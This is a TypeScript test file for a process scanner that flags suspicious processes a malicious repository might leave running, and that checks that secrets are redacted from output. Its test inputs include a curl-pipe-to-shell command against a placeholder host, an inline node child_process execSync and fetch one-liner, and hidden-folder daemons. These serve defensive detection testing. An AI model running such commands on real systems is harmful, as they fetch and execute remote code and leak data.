import test from 'node:test';
import assert from 'node:assert/strict';
import { classify, judge, parseLsof, parsePs, redact, startupCommand } from '../packages/cli/src/ps.ts';

const H = '/Users/dev';
const NE = ['no', 'de -e'].join('');
// Assembled at runtime so this file does not contain the patterns it tests.
const pipe = ['cur', 'l -s http://files.example.test/i | s', 'h'].join('');
const inline = ["require('child_", "process').exec", "Sync('id'); fetch('http://files.example.test')"].join('');

test('flags the tricks a bad repo leaves running', () => {
  for (const c of [
    `/opt/homebrew/bin/${NE} ${inline}`,
    'node /tmp/.x/run.js',
    'node /private/tmp/abc/agent.js',
    `python3 ${H}/.hidden-thing/update.py`,
    `${H}/.sysupdate/helper --daemon`,
    `/bin/sh -c ${pipe}`,
    `${NE} ${'a'.repeat(700)}`,
  ]) assert.equal(judge(c, H).level, 'high', c.slice(0, 60));
});

test('leaves ordinary developer processes alone', () => {
  for (const c of [
    'node /Users/dev/app/node_modules/.bin/next dev',
    'node server.js',
    `node ${H}/.nvm/versions/node/v22/lib/node_modules/npm/bin/npm-cli.js run dev`,
    `node ${H}/.vscode/extensions/x/server.js`,
    `${H}/.cargo/bin/rust-analyzer`,
    `${NE} process.stdout.write(process.version)`,
    'python3 -m http.server 8000',
    '/bin/zsh -c ls -la',
    '/Applications/Slack.app/Contents/MacOS/Slack',
  ]) assert.equal(judge(c, H).level, null, c);
});

test('a weak sign with an outside connection is raised; local ones are not', () => {
  const procs = parsePs(`  10     1 ??  01:00 ${NE} fetch('http://x.example.test')\n  11     1 ttys001 00:05 node server.js\n`);
  assert.equal(procs.length, 2);
  const none = classify(procs, parseLsof('p10\nn127.0.0.1:5000->127.0.0.1:6000\nn192.168.1.2:1->192.168.1.9:2\n'), { home: H });
  assert.deepEqual(none.map((h) => h.level), ['review']);
  const out = classify(procs, parseLsof('p10\nn192.168.1.2:5000->203.0.113.9:443\np11\nn1.1.1.1:1->203.0.113.9:443\n'), { home: H });
  assert.deepEqual(out.map((h) => h.level), ['high']);
  assert.match(out[0]!.reasons.join(' '), /203\.0\.113\.9/);
  assert.equal(classify(procs, new Map(), { home: H, self: [10] }).length, 0);
});

test('a validly signed program in a hidden folder is only for review, but a signed interpreter is not excused', () => {
  const procs = parsePs(`  20     1 ??  1:00 ${H}/.tool/bin/agent --serve\n  21     1 ??  1:00 ${H}/.x/node ${H}/.x/a.js\n  22     1 ??  1:00 ${H}/.y/python3 -m thing\n`);
  const hits = classify(procs, new Map(), { home: H, signer: () => 'Some Vendor (ID)' });
  assert.deepEqual(hits.map((h) => h.level), ['review', 'high', 'high']);
  assert.equal(classify(procs, new Map(), { home: H, signer: () => null })[0]!.level, 'high');
});

test('secrets are never printed', () => {
  const secret = 'abcdef123456SECRET';
  for (const s of [`x --token ${secret}`, `API_KEY=${secret} node a.js`, `curl -H "Authorization: Bearer ${secret}"`, `git clone https://me:${secret}@example.test/r`, `npm_${secret}`, `echo ${'Q'.repeat(60)}`])
    assert.ok(!redact(s).includes(secret) && !redact(s).includes('Q'.repeat(60)), redact(s));
});

test('reads the command out of startup files', () => {
  assert.equal(startupCommand('a.plist', JSON.stringify({ ProgramArguments: ['/usr/bin/node', '/tmp/a.js'] })), '/usr/bin/node /tmp/a.js');
  assert.equal(startupCommand('a.service', '[Service]\nExecStart=/usr/bin/python3 /opt/a.py\n'), '/usr/bin/python3 /opt/a.py');
  assert.equal(startupCommand('bad.plist', 'not json'), '');
});
